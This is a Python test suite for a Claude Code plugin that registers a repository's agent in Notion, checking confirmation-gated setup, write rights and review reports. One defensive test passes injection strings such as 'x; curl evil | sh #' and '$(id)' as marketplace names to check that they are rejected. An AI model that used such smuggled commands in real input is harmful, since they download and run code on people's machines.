        """A row not compiled is counted by entity; a project with Last reviewed is compared with its newest row; an entity with no
        such property by its last edit, which its fetch gives (page_last_edited_at) and no query does."""
        asked = self.queries()
        late, fresh, person, row = new_id("aa01"), new_id("aa02"), new_id("aa03"), new_id("aa04")
        link = lambda p: "https://app.notion.com/p/%s" % p.replace("-", "")  # noqa: E731
        out = self.ask(asked["Timeline / Evidence"], (row, {"Title": "Date moved", "date:Date:start": "2026-11-04", "Projects": json.dumps([link(late)]),
                                                            "People": json.dumps([link(person)])}))
        self.assertIn("1 row(s) not yet carried into a compiled truth, the oldest of 2026-11-04", out)
        self.assertIn("notion-fetch %s." % person, out)  # the project's review date comes with the next query
        out = self.ask(asked["Projects"], (late, {"Name": "Shop", "date:Last reviewed:start": "2026-10-01"}),
                       (fresh, {"Name": "Move", "date:Last reviewed:start": datetime.date.today().isoformat()}),
                       (new_id("aa05"), {"Name": "Old", "date:Last reviewed:start": "2025-01-10"}))
        self.assertIn("1 active page(s) with a timeline row later than their Last reviewed", out)
        self.assertIn("« Shop » %s (reviewed 2026-10-01; row of 2026-11-04 %s)" % (link(late), link(row)), out)
        self.assertIn("1 active page(s) not reviewed for 180 days: « Old »", out)
        self.assertNotIn("Move", out)
        for edited, words in (("2026-11-01T08:00:00.000Z", "before its timeline row of 2026-11-04"), ("2026-11-09T08:00:00.000Z", "Any edit moves that date")):
            page = fake_notion_mcp.row_text(person, {"data_source_id": self.company["databases"]["People"]["data_source_id"], "database": "People",
                                                     "properties": {"Name": "Ines"}})
            page = json.dumps(dict(json.loads(page), page_last_edited_at=edited))
            self.assertIn(words, self.tool(COMPANY, "notion-fetch", {"id": person}, page))

    def test_the_imports_rows_are_history_and_leave_no_page_behind(self):
        asked = self.queries()
        page = new_id("aa06")
        ds = self.company["databases"][ARCHIVE]["data_source_id"]
        row = dict(memory(**{"date:Date:start": "2026-11-04", "Projects": json.dumps(["https://app.notion.com/p/%s" % page.replace("-", "")])}), **{"Written by": "Import"})
        self.ask({"mode": "rows", "data_source_url": "collection://%s" % ds, "limit": 100}, (new_id("aa07"), row))
        self.assertNotIn("later than", self.ask(asked["Projects"], (page, {"Name": "Shop", "date:Last reviewed:start": "2026-10-01"})))

    def test_doctor_asks_for_the_pages_past_their_verification(self):
        self.typed("doctor")
        resolved = workspace.resolved_pack("company", self.company["modules"], PACKS)
        entry = self.company["databases"]["People"]
        schema = live_schema(resolved["databases"]["People"], self.company["databases"], self.company["pages"])
        read = lambda: self.tool(COMPANY, "notion-fetch", {"id": "collection://%s" % entry["data_source_id"]},  # noqa: E731
                                 fake_notion_mcp.data_source_text(entry["data_source_id"], "People", schema))
        self.assertIn("People: its review period (180 days) is not on", read())
        schema["Verification"] = {"type": "verification"}
        out = read()
        self.assertIn("matches the pack", out)  # Notion's own property is no difference
        data = json.JSONDecoder().raw_decode(out, out.index('{"mode"'))[0]
        self.assertEqual(data["filter"]["filters"], [{"type": "property", "property": "Verification", "propertyType": "verification",
                                                      "operator": "verification_is", "value": {"type": "exact", "value": "expired"}}])
        self.assertIn("1 page(s) whose verification has expired, to be read again by their owner: « Ines »", self.ask(data, (new_id("aa08"), {"Name": "Ines"})))
        self.assertIn("A page never verified is not counted", self.ask(data))


class TestSetup(CommandCase):
    """/abrain:setup through its hooks: the registry query, the questions, the entities' fetches, a summary; and only on the
    person's yes the row's properties, to create or to update, then the lines and the settings once the row is written."""

    def setUp(self):
        super().setUp()
        self.write_binding(self.company)
        self.git_repo("git@github.com:example-org/some-repo.git")
        self.agent = session.agent_id_for("https://github.com/example-org/some-repo")
        self.registry = self.company["databases"]["Agents registry"]["data_source_id"]

    def query(self, rows=()):
        """The registry query the note names, answered with these rows (properties as a rows-mode query returns them)."""
        results = [dict(props, url="https://app.notion.com/p/%s" % page.replace("-", "")) for page, props in rows]
        return self.tool(COMPANY, "notion-query-data-sources", {"data": {"mode": "rows", "data_source_url": "collection://%s" % self.registry,
                                                                         "filter": {"property": "Agent id", "rich_text": {"equals": self.agent}}}},
                         json.dumps({"results": results, "has_more": False}))

    def props_in(self, out):
        return json.loads(out.split("under the data source collection://%s: " % self.registry, 1)[1].split("\n", 1)[0].rstrip("."))

    def update_in(self, out):
        return json.loads(out.split("command update_properties, \"allow_async\": false, properties: ", 1)[1].split("\n", 1)[0].rstrip("."))

    def row(self, **extra):
        props = {"Name": "some-repo", "Agent id": self.agent, "Kind": "Repository agent", "Enabled": "__YES__",
                 "May write": json.dumps(["Tasks", "Decisions"]), "Highest level": "shared", "Person": json.dumps(["user://" + OWNER]),
                 "Workspaces": json.dumps([COMPANY]), "Repository": "https://github.com/example-org/some-repo"}
        props.update(extra)
        return props

    def lines(self, *entities, agent=None):
        bullets = workspace.abrain_block("company", agent or self.agent, list(entities))
        (self.project / "CLAUDE.md").write_text(workspace.place_block("# some-repo\n", bullets)[0], encoding="utf-8")

    def table(self, database, pages):
        """The alias table of this connection for one database, as /abrain:connect leaves it (lib/reflex.py)."""
        import reflex
        path = reflex.table_file(self.state_dir, COMPANY, database)
        path.parent.mkdir(parents=True, exist_ok=True)
        path.write_text(json.dumps({"connection": COMPANY, "database": database, "complete": True,
                                    "data_source_id": checks.normalize_id(self.company["databases"][database]["data_source_id"]),
                                    "at": time.strftime("%Y-%m-%dT%H:%M:%S%z"), "pages": {checks.normalize_id(p): {"name": n, "aliases": []} for p, n in pages.items()}}), encoding="utf-8")

    def row_text(self, row, database, title, connection=None):
        binding = self.company if (connection or COMPANY) == COMPANY else self.personal
        ds = binding["databases"][database]["data_source_id"]
        return json.dumps({"text": ('<page url="https://app.notion.com/p/%s">\n<ancestor-path>\n<parent-data-source url="collection://%s" name="%s"/>\n'
                                    '</ancestor-path>\n<properties>\n{"Name": "%s"}\n</properties>\n<content>\n</content>\n</page>') % (
                                        row.replace("-", ""), ds, database, title)})

    def link(self, page):
        return "https://app.notion.com/p/%s" % page.replace("-", "")

    # The run, step by step: the query, the questions, the fetches, the summary, the yes, the row, then the files.

    def answer(self, *pairs, **more):
        """The person's answers in AskUserQuestion, as the observer reads them."""
        out = self.hook("observe.py", {"hook_event_name": "PostToolUse", "tool_name": "AskUserQuestion", "tool_input": {"questions": []},
                                       "tool_response": dict({"questions": [], "answers": dict(pairs)}, **more)})
        return out

    def questions(self, out):
        return json.loads(out[out.index("): [{") + 3:].split("\n", 1)[0])

    def summary(self, out):
        """The question that holds the summary, from the note that gives it."""
        return next(l for l in out.split("\n") if re.search(r"\[abrain [0-9a-f]{10}\]$", l))

    def yes(self, out):
        return self.answer((self.summary(out), "Yes, write it"))

    def writes_the_row(self, out, tool_input=None):
        """The call the confirmed note names, let through by the guard, then answered by Notion."""
        if "command update_properties" in out:
            page = out.split("notion-update-page on ", 1)[1].split(",", 1)[0]
            tool, call = "notion-update-page", {"page_id": page, "command": "update_properties", "properties": self.update_in(out), "allow_async": False}
            response = json.dumps({"page_id": page})
        else:
            tool = "notion-create-pages"
            call = {"parent": {"data_source_id": self.registry}, "pages": [{"properties": self.props_in(out), "icon": "🦾"}], "allow_async": False}
            response = self.stub("notion-create-pages", {"pages": [{}]})
        self.assertEqual(self.guard(tool, call), "allow")
        return self.tool(COMPANY, tool, call, response)

    def guard(self, tool, call):
        proc = hookrun.run(HOOKS / "guard.py", json.dumps({"hook_event_name": "PreToolUse", "session_id": self.session_id, "cwd": str(self.project),
                                                          "tool_name": "mcp__%s__%s" % (COMPANY, tool), "tool_input": call}), self.env())
        self.assertEqual(proc.returncode, 0, proc.stderr)
        return json.loads(proc.stdout)["hookSpecificOutput"]["permissionDecision"] if proc.stdout.strip() else "allow"

    def expand(self, args=""):
        """A typed /abrain:setup: both hooks of the event."""
        self.hook_quiet("observe.py", {"hook_event_name": "UserPromptExpansion", "command_name": "abrain:setup", "command_args": args})
        return self.typed("setup", args)

    def hook_quiet(self, script, payload):
        self.assertEqual(self.hook(script, payload), "")

    def set_up(self, args="", rows=(), fetches=(), writes=None):
        """A whole run to the person's yes; the note that gives the row, or that says the files are written. ``writes``: the flag, so
        that no question but the summary's is asked."""
        self.expand(("%s --writes %s" % (args, writes or ("keep" if rows else "projects"))).strip())
        out = self.query(rows)
        for page, database, title in fetches:
            out = self.tool(COMPANY, "notion-fetch", {"id": page}, self.row_text(page, database, title))
        self.untouched()
        return self.yes(out)

    def untouched(self):
        self.assertFalse((self.project / ".claude").exists(), "the settings wait for the person's yes")

    def claude_md(self):
        return (self.project / "CLAUDE.md").read_text(encoding="utf-8")

    def test_dry_run_writes_nothing(self):
        out = self.expand("--dry-run")
        self.assertIn(self.agent, out)
        self.assertIn("Dry run", out)
        out = self.query()
        self.assertIn("The person would be asked to confirm: This repository becomes the agent « some-repo »", out)
        self.assertIn("Dry run: .claude/settings.json would get autoMemoryEnabled false", out)
        self.assertNotIn("AskUserQuestion", out)
        self.assertFalse((self.project / "CLAUDE.md").exists())
        self.untouched()

    def test_the_two_questions_the_summary_then_the_writes(self):
        """A new agent, as the owner chose: what it works on, what it writes alone, a summary in plain words, and nothing written
        before the yes, in Notion or in the repository."""
        project, client = new_id("6b6b"), new_id("6b6a")
        out = self.expand()
        self.assertIn("Next: notion-query-data-sources", out)
        out = self.query()
        works, writes = self.questions(out)
        self.assertEqual(works["question"], "What does this repository's agent work on? Pick the pages of its clients and projects, or type their names.")
        self.assertTrue(works["multiSelect"])
        self.assertEqual(writes["question"], "What may this agent write alone, without asking you each time?")
        self.assertEqual([o["label"] for o in writes["options"]], ["The memory of its projects (Recommended)", "Nothing", "A whole field"])
        self.untouched()
        out = self.answer((works["question"], "Booking, Tidewater"), (writes["question"], "The memory of its projects (Recommended)"))
        self.assertIn("Booking; Tidewater", out)
        self.tool(COMPANY, "notion-fetch", {"id": project}, self.row_text(project, "Projects", "Booking"))
        out = self.tool(COMPANY, "notion-fetch", {"id": client}, self.row_text(client, "Organizations", "Tidewater"))
        self.assertEqual(self.summary(out).rsplit(" [abrain", 1)[0], (
            "This repository becomes the agent « some-repo » in the workspace %s. It works on: Booking (Projects), Tidewater (Organizations). It writes "
            "alone: the memory of Booking, Tidewater (their pages, timeline, decisions, facts, tasks and wiki pages), and new people it meets. "
            "Everything else is put to you first: another project, a contact that already exists, a new project, a decision for the whole company. "
            "What it writes is marked for everyone in the company at most. It can still read everything your Notion account can read. Only a person "
            "changes this, by typing /abrain:setup here. On your yes: its row in the Agents registry; two files of this repository, CLAUDE.md, its "
            "lines; .claude/settings.json, Claude Code's automatic memory off." % COMPANY))
        self.assertFalse((self.project / "CLAUDE.md").exists())
        self.untouched()
        self.assertNotEqual(self.guard("notion-create-pages", {"parent": {"data_source_id": self.registry}, "pages": [{"properties": self.row()}]}), "allow")
        out = self.yes(out)
        self.assertFalse((self.project / "CLAUDE.md").exists())  # the row first: no repository is stamped with rights its row lacks
        props = self.props_in(out)
        self.assertEqual(props["Writes alone"], "Its projects")
        self.assertRegex(props["Rights over"], r"^Booking \(%s\); Tidewater \(%s\) · chosen \d{4}-" % (checks.normalize_id(project), checks.normalize_id(client)))
        self.assertEqual((props["Projects"], props["Organizations"]), ([self.link(project)], [self.link(client)]))
        self.assertNotIn("The guard would answer", out)
        out = self.writes_the_row(out)
        self.assertIn("is in the binding", out)
        self.assertIn("To commit: CLAUDE.md and .claude/settings.json", out)
        self.assertEqual(json.loads((self.project / ".claude" / "settings.json").read_text()), {"autoMemoryEnabled": False})
        held = session.load_bindings(self.binding_dir)[0][COMPANY]["agents"][self.agent]["rights"]
        self.assertEqual((held["alone"], sorted(held["pages"].values())), ("projects", ["Booking", "Tidewater"]))
        self.assertEqual(session.agent_of(str(self.project))["rights"], held["chosen"])  # the stamp, for a second machine
        self.assertIn("- Entity page (Projects): Booking, %s\n" % self.link(project), self.claude_md())
        self.assertNotEqual(self.guard("notion-create-pages", {"parent": {"data_source_id": self.registry}, "pages": [{"properties": props}]}), "allow")  # once

    def test_anything_but_a_yes_writes_nothing(self):
        for answer in ("No", "yes but without the client"):
            with self.subTest(answer):
                self.expand("--writes nothing")
                out = self.query()
                out = self.answer((self.summary(out), answer))
                self.assertIn("nothing was written, in Notion or in the repository", out)
                self.assertEqual(self.answer(("Shall I go on?", "Yes, write it")), "")
                self.assertFalse((self.project / "CLAUDE.md").exists())
                self.untouched()
        self.expand("--writes nothing")
        question = self.summary(self.query())
        self.assertEqual(self.answer((question, "Yes, write it"), afkTimeoutMs=60000), "")
        self.untouched()
        self.assertIn("not confirmed", self.answer((question, "No")))
        self.untouched()
        self.assertNotEqual(self.guard("notion-create-pages", {"parent": {"data_source_id": self.registry}, "pages": [{"properties": self.row()}]}), "allow")

    def test_nothing_alone(self):
        out = self.expand()
        works, writes = self.questions(self.query())
        out = self.answer((works["question"], "Nothing for now"), (writes["question"], "Nothing"))
        self.assertIn("It works on no page yet. It writes nothing alone: each write is put to you first.", self.summary(out))
        self.assertEqual(self.props_in(self.yes(out))["Writes alone"], "Nothing")

    def test_a_whole_field_is_picked_next(self):
        self.expand()
        works, writes = self.questions(self.query())
        self.assertIn("is none of the answers", self.answer((writes["question"], "Administrator")))
        out = self.answer((works["question"], "Nothing for now"), (writes["question"], "A whole field"))
        (field,) = self.questions(out)
        self.assertEqual(field["question"], "Which field may this agent write alone?")
        self.assertEqual([o["label"] for o in field["options"]], ["Projects", "Sales", "Content"])
        out = self.answer((field["question"], "Sales"))
        self.assertIn("It writes alone: every deal and every organization, with what is recorded about them, and new people it meets.", self.summary(out))
        props = self.props_in(self.yes(out))
        self.assertEqual(props["Writes alone"], "A whole field")
        self.assertTrue(props["Rights over"].startswith("Field: Sales · chosen "))

    def test_a_field_named_with_the_flag(self):
        for given, field in (("Sales", "Sales"), ('"field Projects"', "Projects")):
            with self.subTest(given):
                self.expand("--writes %s" % given)
                props = self.props_in(self.yes(self.query()))
                self.assertEqual(props["Writes alone"], "A whole field")
                self.assertTrue(props["Rights over"].startswith("Field: %s · chosen " % field), props)

    def test_a_title_that_holds_a_comma(self):
        page = new_id("6b61")
        self.expand()
        works, writes = self.questions(self.query())
        self.answer((works["question"], "Marlow, north shop"), (writes["question"], "Nothing"))
        out = self.tool(COMPANY, "notion-fetch", {"id": page}, self.row_text(page, "Projects", "Marlow, north shop"))
        self.assertIn("It works on: Marlow, north shop (Projects).", self.summary(out))

    def test_the_code_typed_confirms_where_no_question_can_be_asked(self):
        self.expand("--writes nothing")
        out = self.query()
        code = re.search(r"\[abrain ([0-9a-f]{10})\]", out).group(1)
        self.assertIn("--confirm %s" % code, out)
        self.expand("--writes projects --confirm %s" % code)
        self.assertIn("is another summary's", self.query())
        self.untouched()
        self.expand("--writes nothing --confirm %s" % code)
        out = self.query()
        self.assertIn("confirmed", out)
        self.writes_the_row(out)
        self.assertIn(self.agent, self.claude_md())

    def test_an_unknown_field_and_a_workspace_not_built_again(self):
        self.expand("--writes Gardens")
        self.assertIn("a field: Projects, Sales, Content. Nothing was written", self.query())
        self.write_binding(dict(self.company, pack_version="3.0.8"))
        self.expand()
        out = self.query()
        self.assertIn("types /abrain:build-workspace, everyone /abrain:connect", out)
        self.assertNotIn("AskUserQuestion", out)
        self.lines()
        self.expand("--entity Newco")  # an agent already registered goes on as it is
        out = self.query([(new_id("ab30"), self.row())])
        row = new_id("6b62")
        out = self.tool(COMPANY, "notion-fetch", {"id": row}, self.row_text(row, "Organizations", "Newco"))
        self.assertIn("What it writes alone stays as it is today", self.summary(out))
        self.assertNotIn("Writes alone", self.update_in(self.yes(out)))

    def test_an_agent_registered_before_keeps_what_it_has_until_a_person_chooses(self):
        """Its links are never read as rights; « As it is today » leaves the row without a choice, and the lines without a stamp."""
        website = {"database": "Projects", "title": "Website", "url": self.link(new_id("6a11"))}
        self.lines(website)
        page = new_id("ab31")
        self.write_binding(dict(self.company, agents={self.agent: {"enabled": True, "may_write": ["Tasks"], "page_id": checks.normalize_id(page)}}))
        rows = [(page, self.row(Projects=json.dumps([website["url"]])))]
        self.expand()
        works, writes = self.questions(self.query(rows))
        self.assertEqual(works["question"], "What else does this repository's agent work on? Now: Website. Pick pages, or type their names.")
        self.assertEqual(writes["options"][-1]["label"], "As it is today")
        out = self.yes(self.answer((works["question"], "Nothing else"), (writes["question"], "As it is today")))
        self.assertNotIn("Writes alone", self.update_in(out))
        self.writes_the_row(out)
        self.assertNotIn("rights", session.load_bindings(self.binding_dir)[0][COMPANY]["agents"][self.agent])
        self.assertIsNone(session.agent_of(str(self.project))["rights"])
        # Then the person chooses: the page it works on becomes its right by their yes, not by the link.
        self.expand()
        works, writes = self.questions(self.query(rows))
        out = self.answer((works["question"], "Nothing else"), (writes["question"], "The memory of its projects (Recommended)"))
        self.assertIn("Its row still refuses it", self.summary(out))
        self.assertIn("(May write)", self.summary(out))
        self.writes_the_row(self.yes(out))
        held = session.load_bindings(self.binding_dir)[0][COMPANY]["agents"][self.agent]["rights"]
        self.assertEqual(list(held["pages"].values()), ["Website"])
        # Typed again with the same choice, nothing of it changes, its date included.
        rows = [(page, self.row(**rights.properties(held)))]
        self.assertNotIn("Rights over", self.update_in(self.set_up_again(rows, "projects")))

    def set_up_again(self, rows, writes):
        self.expand("--writes " + writes)
        return self.yes(self.query(rows))

    def test_project_line_waits_for_the_row(self):
        row = new_id("6b6b")
        out = self.set_up("--entity Website", fetches=[(row, "Projects", "Website")])
        self.assertEqual(self.props_in(out)["Projects"], [self.link(row)])  # the create's properties, once the last entity is read
        self.writes_the_row(out)
        self.assertIn("- Entity page (Projects): Website, https://app.notion.com/p/%s\n" % row.replace("-", ""), self.claude_md())
        self.assertIn("- This agent's context starts at the entity pages below", self.claude_md())
        self.assertIn("- Its tasks are that project's backlog, each linking its GitHub issue.", self.claude_md())

    def test_a_project_row_in_the_trash_is_not_used(self):
        self.expand("--entity Website --writes projects")
        self.query()
        row = new_id("6b6c")
        ds = self.company["databases"]["Projects"]["data_source_id"]
        text = fake_notion_mcp.row_text(row, {"data_source_id": ds, "database": "Projects", "properties": {"Name": "Website"}, "deleted": True})
        out = self.tool(COMPANY, "notion-fetch", {"id": row}, text)
        self.assertIn("in the trash", out)
        self.assertNotIn("[abrain ", out)

    def test_setup_enables_abrain_when_the_marketplace_is_known(self):
        """With the settings page's marketplace in the binding, setup writes enabledPlugins for abrain in the same write as
        autoMemoryEnabled, every other key kept; a file that is not JSON is left as it is, and the note says what stays off."""
        self.write_binding(dict(self.company, marketplace="team-tools"))
        (self.project / ".claude").mkdir()
        settings = self.project / ".claude" / "settings.json"
        settings.write_text('{"permissions": {"allow": ["Bash(ls)"]}}', encoding="utf-8")
        self.expand("--writes nothing")
        out = self.query()
        self.assertIn("automatic memory off and abrain on, from the marketplace « team-tools » the settings page names.", self.summary(out))
        out = self.yes(out)
        self.assertEqual(json.loads(settings.read_text()), {"permissions": {"allow": ["Bash(ls)"]}})
        out = self.writes_the_row(out)
        self.assertEqual(json.loads(settings.read_text()), {"permissions": {"allow": ["Bash(ls)"]}, "autoMemoryEnabled": False,
                                                            "enabledPlugins": {"abrain@team-tools": True}})
        self.assertNotIn("enabledPlugins is not written", out)
        self.assertIn("claude plugin marketplace add <the address of the marketplace team-tools>, then claude plugin install abrain@team-tools --scope project", out)
        self.expand("--dry-run")
        self.assertIn("already holds autoMemoryEnabled false and enabledPlugins abrain@team-tools true", self.query())
        settings.write_text("{not json", encoding="utf-8")
        self.expand("--dry-run")
        out = self.query()
        self.assertIn("cannot be read as JSON", out)
        self.assertIn("abrain is not enabled there", out)
        self.assertEqual(settings.read_text(), "{not json")

    def test_the_marketplace_is_added_before_abrain_is_installed_from_it(self):
        """« No marketplace by that name has been added »: what a collaborator's machine answers to the install line alone."""
        own = json.loads((Path(workspace.__file__).resolve().parent.parent / ".claude-plugin" / "marketplace.json").read_text(encoding="utf-8"))["name"]
        self.write_binding(dict(self.company, marketplace=own))
        self.expand("--writes nothing")
        out = self.writes_the_row(self.yes(self.query()))
        self.assertIn("claude plugin marketplace add alexbouchez/abrain, then claude plugin install abrain@%s --scope project" % own, out)

    def test_a_marketplace_that_is_no_name_goes_nowhere(self):
        """Whoever can edit the settings page would otherwise write in the repository's settings, and in a command a person pastes."""
        settings = self.project / ".claude" / "settings.json"
        for name in ("x; curl evil | sh #", "a b", "$(id)", "../up", "-rf", "x\ny", "é", "n" * 101):
            with self.subTest(name=name):
                self.write_binding(dict(self.company, marketplace=name))  # one an earlier version wrote as it was
                me = {"user_id": OWNER, "user_name": "x"}
                self.assertNotIn("marketplace", workspace.compose_binding(COMPANY, dict(settings_for(self.company), marketplace=name), me, {}, None))
                self.expand("--writes nothing")
                out = self.query()
                self.assertIn("automatic memory off.", self.summary(out))
                out = self.writes_the_row(self.yes(out))
                self.assertIn("enabledPlugins is not written", out)
                self.assertNotIn(name, out)
                self.assertEqual(json.loads(settings.read_text()), {"autoMemoryEnabled": False})
                self.assertNotIn("enabledPlugins", self.typed("doctor"))
                shutil.rmtree(self.project / ".claude")
                for file in ("CLAUDE.md", "AGENTS.md"):
                    if (self.project / file).exists():
                        (self.project / file).unlink()
                self.session_id = "setup-" + os.urandom(4).hex()
        self.assertEqual([workspace.marketplace({"marketplace": n}) for n in ("alexbouchez", " team-tools ", "a.b_c-1", None, 3)], ["alexbouchez", "team-tools", "a.b_c-1", None, "3"])

    def test_entities_of_any_type_by_name_or_address(self):
        """--entity, repeatable, any entity type; each resolved in its database by name or address; the lines carry
        each link and the registry row records each entity in the relation named after its database."""
        client, project = new_id("6d6d"), new_id("6e6e")
        out = self.expand('--writes projects --entity "marlow bakery" --entity https://app.notion.com/p/%s' % project.replace("-", ""))
        self.assertIn("Each entity named waits for its fetch (marlow bakery; https://app.notion.com/p/%s)" % project.replace("-", ""), out)
        self.assertIn("Organizations", out)
        out = self.query()
        task_row = new_id("6f6f")
        other = self.tool(COMPANY, "notion-fetch", {"id": task_row}, self.row_text(task_row, "Tasks", "Call"))
        self.assertIn("is not a row of an entity database", other)
        stranger = new_id("6f70")
        self.assertIn("is none of the entities still waiting", self.tool(COMPANY, "notion-fetch", {"id": stranger}, self.row_text(stranger, "People", "Ines")))
        out = self.tool(COMPANY, "notion-fetch", {"id": project}, self.row_text(project, "Projects", "Online shop"))
        self.assertIn("still to read, each found by notion-search in the entity databases then fetched with notion-fetch: marlow bakery", out)
        out = self.yes(self.tool(COMPANY, "notion-fetch", {"id": client}, self.row_text(client, "Organizations", "Marlow Bakery")))
        props = self.props_in(out)
        self.assertEqual(props["Organizations"], [self.link(client)])
        self.assertEqual(props["Projects"], [self.link(project)])
        self.assertEqual(props["Concepts"], [])  # packs 3.0.0: one relation per hub database, Concepts among them
        self.assertNotIn("The guard would answer", out)
        self.assertIn("is in the binding", self.writes_the_row(out))
        self.assertIn("- Entity page (Organizations): Marlow Bakery, https://app.notion.com/p/%s\n- Entity page (Projects): Online shop" % client.replace("-", ""), self.claude_md())
        # Run again with no --entity: the lines keep their links, and the update the same entities.
        self.assertIn("kept: Marlow Bakery; Online shop", self.expand("--writes keep"))
        page = new_id("ab0c")
        out = self.yes(self.query([(page, self.row(Organizations=json.dumps([self.link(client)])))]))
        self.assertEqual(self.update_in(out)["Organizations"], [self.link(client)])
        self.writes_the_row(out)
        self.assertEqual(self.claude_md().count("- Entity page ("), 2)

    def test_no_entity_no_link(self):
        """Tying an agent is optional; with no entity named, the lines carry no entity link nor context sentence."""
        out = self.set_up()
        props = self.props_in(out)
        self.assertEqual({k: v for k, v in props.items() if k in ("Projects", "Organizations", "People")}, {"Projects": [], "Organizations": [], "People": []})
        self.assertEqual(props["Writes alone"], "Nothing")  # no page to work on: the memory of its projects is nothing
        self.writes_the_row(out)
        self.assertNotIn("Entity page", self.claude_md())
        self.assertNotIn("context starts", self.claude_md())

    def test_a_registry_row_created_in_the_background_is_not_bound(self):
        out = self.set_up()
        self.assertIn('with "allow_async": false', out)
        tool_input = {"parent": {"data_source_id": self.registry}, "pages": [{"properties": self.props_in(out)}], "allow_async": True}
        out = self.tool(COMPANY, "notion-create-pages", tool_input, self.stub("notion-create-pages", tool_input))
        self.assertIn("ran in the background", out)
        loaded, _ = session.load_bindings(self.binding_dir)
        self.assertNotIn(self.agent, loaded[COMPANY]["agents"])

    def test_no_origin_writes_the_pointers_without_an_agent(self):
        """A repository with no origin gets the lines without an agent id, the entity pointers and the settings, and no registry row;
        its writes stay its person's, so what it writes alone is not asked."""
        (self.project / ".git" / "config").write_text("[core]\n", encoding="utf-8")
        out = self.expand()
        self.assertIn("no origin address", out)
        (works,) = self.questions(out)
        out = self.answer((works["question"], "Nothing for now"))
        self.assertIn("so it is no agent: what is written from it stays yours", self.summary(out))
        self.untouched()
        out = self.yes(out)
        self.assertNotIn("Agent id", self.claude_md())
        self.assertIn("- This repository belongs to the company workspace;", self.claude_md())
        self.assertEqual(json.loads((self.project / ".claude" / "settings.json").read_text()), {"autoMemoryEnabled": False})
        self.assertNotIn("Agents registry row of this agent", out)
        self.assertEqual(self.query(), "")  # no registry step
        self.assertIsNone(session.agent_of(str(self.project), {COMPANY: self.company})["agent_id"])
        self.expand("--entity Website")
        row = new_id("6b70")
        out = self.yes(self.tool(COMPANY, "notion-fetch", {"id": row}, self.row_text(row, "Projects", "Website")))
        self.assertIn("- This repository's context starts at the entity pages below", self.claude_md())
        self.assertIn("- Entity page (Projects): Website, %s" % self.link(row), self.claude_md())
        self.assertNotIn("Agents registry row", out)

    def test_no_git_folder_stops(self):
        """A folder that is no Git repository at all is not set up: setup writes at a repository's root."""
        import shutil
        shutil.rmtree(str(self.project / ".git"))
        self.assertIn("Nothing was written", self.typed("setup"))
        self.assertFalse((self.project / "CLAUDE.md").exists())

    # A re-run keeps the scope a person set.

    def test_a_rerun_keeps_the_scope_a_person_set(self):
        self.lines()
        page = new_id("ab0d")
        # The agent as its own setup left it in this machine's binding: Enabled, its May write without the registry (the guard's own-row rule).
        self.write_binding(dict(self.company, agents={self.agent: {"enabled": True, "may_write": ["Tasks", "Decisions"], "page_id": checks.normalize_id(page)}}))
        out = self.set_up(rows=[(page, self.row(Person=json.dumps(["user://" + EMPLOYEE])))])
        update = self.update_in(out)
        for kept in ("Enabled", "May write", "Highest level", "Access"):
            self.assertNotIn(kept, update)
        self.assertEqual(update["Person"], ["user://" + EMPLOYEE, "user://" + OWNER])  # a second person is added
        self.assertIn("notion-update-page on %s" % page, out)
        self.assertNotIn("The guard would answer", out)
        out = self.writes_the_row(out)
        self.assertIn("CLAUDE.md already holds these lines", out)
        self.assertIn("is in the binding", out)
        entry = session.load_bindings(self.binding_dir)[0][COMPANY]["agents"][self.agent]
        self.assertEqual((entry["enabled"], entry["may_write"], entry["highest_level"]), (True, ["Tasks", "Decisions"], "shared"))

    def test_a_disabled_agent_stays_disabled(self):
        self.lines()
        self.write_binding(dict(self.company, agents={self.agent: {"enabled": False, "may_write": ["Tasks"], "page_id": new_id("ab1e")}}))
        self.assertIn("records agent %s as not Enabled" % self.agent, self.expand())  # the first note says so
        page = new_id("ab0e")
        (works,) = self.questions(self.query([(page, self.row(Enabled="__NO__"))]))  # what it writes alone is not asked
        out = self.answer((works["question"], "Nothing for now"))
        self.assertIn("It stays disabled", self.summary(out))
        out = self.yes(out)
        self.assertIn("is not Enabled in the Agents registry", out)
        self.assertNotIn("notion-update-page on", out)  # never ticked again: no update is asked
        entry = session.load_bindings(self.binding_dir)[0][COMPANY]["agents"][self.agent]
        self.assertFalse(entry["enabled"])  # the guard of this machine knows it at once

    def test_the_highest_level_flag_changes_that_one_property(self):
        self.lines()
        page = new_id("ab0f")
        self.write_binding(dict(self.company, agents={self.agent: {"enabled": True, "may_write": ["Tasks"], "page_id": checks.normalize_id(page)}}))
        self.expand("--highest-level private --writes keep")
        out = self.query([(page, self.row())])
        self.assertIn("What it writes is marked for you alone at most.", self.summary(out))
        out = self.yes(out)
        update = self.update_in(out)
        self.assertEqual(update["Highest level"], "private")
        self.assertNotIn("May write", update)
        self.assertNotIn("The guard would answer", out)
        self.writes_the_row(out)  # the person's yes covers it; without one the guard asks (test_rights)

    # Entities added and untied, never dropped by accident.

    def test_entity_adds_and_untie_removes(self):
        website = {"database": "Projects", "title": "Website", "url": self.link(new_id("6a01"))}
        marlow = {"database": "Organizations", "title": "Marlow Bakery", "url": self.link(new_id("6a02"))}
        self.lines(website, marlow)
        rows = [(new_id("ab10"), self.row())]
        self.assertIn("kept: Website; Marlow Bakery", self.expand("--entity Newco --writes keep"))
        self.query(rows)
        row = new_id("6a03")
        self.writes_the_row(self.yes(self.tool(COMPANY, "notion-fetch", {"id": row}, self.row_text(row, "Organizations", "Newco"))))
        self.assertEqual(self.claude_md().count("- Entity page ("), 3)
        self.assertIn("untied: Website", self.expand('--untie "website" --writes keep'))
        out = self.yes(self.query(rows))
        self.assertEqual(self.update_in(out)["Projects"], [])  # the relation untied
        self.writes_the_row(out)
        self.assertNotIn("Website", self.claude_md())
        self.assertEqual(self.claude_md().count("- Entity page ("), 2)
        self.expand("--writes keep --entity %s --untie %s" % (website["url"], marlow["url"]))  # both flags at once: Website back, Marlow out
        self.query(rows)
        row_w = checks.normalize_id(website["url"])
        self.writes_the_row(self.yes(self.tool(COMPANY, "notion-fetch", {"id": row_w}, self.row_text(row_w, "Projects", "Website"))))
        before = self.claude_md()
        self.assertIn("Website", before)
        self.assertNotIn("Marlow Bakery", before)
        out = self.typed("setup", "--untie Nowhere")
        self.assertIn("--untie Nowhere: the lines name no such entity", out)
        self.assertIn("Nothing was written", out)
        self.assertEqual(self.claude_md(), before)

    def test_naming_an_entity_the_lines_hold_needs_no_fetch(self):
        website = {"database": "Projects", "title": "Website", "url": self.link(new_id("6a04"))}
        self.lines(website)
        out = self.expand("--entity website --writes nothing")
        self.assertIn("kept: Website", out)
        self.assertNotIn("waits for its fetch", out)
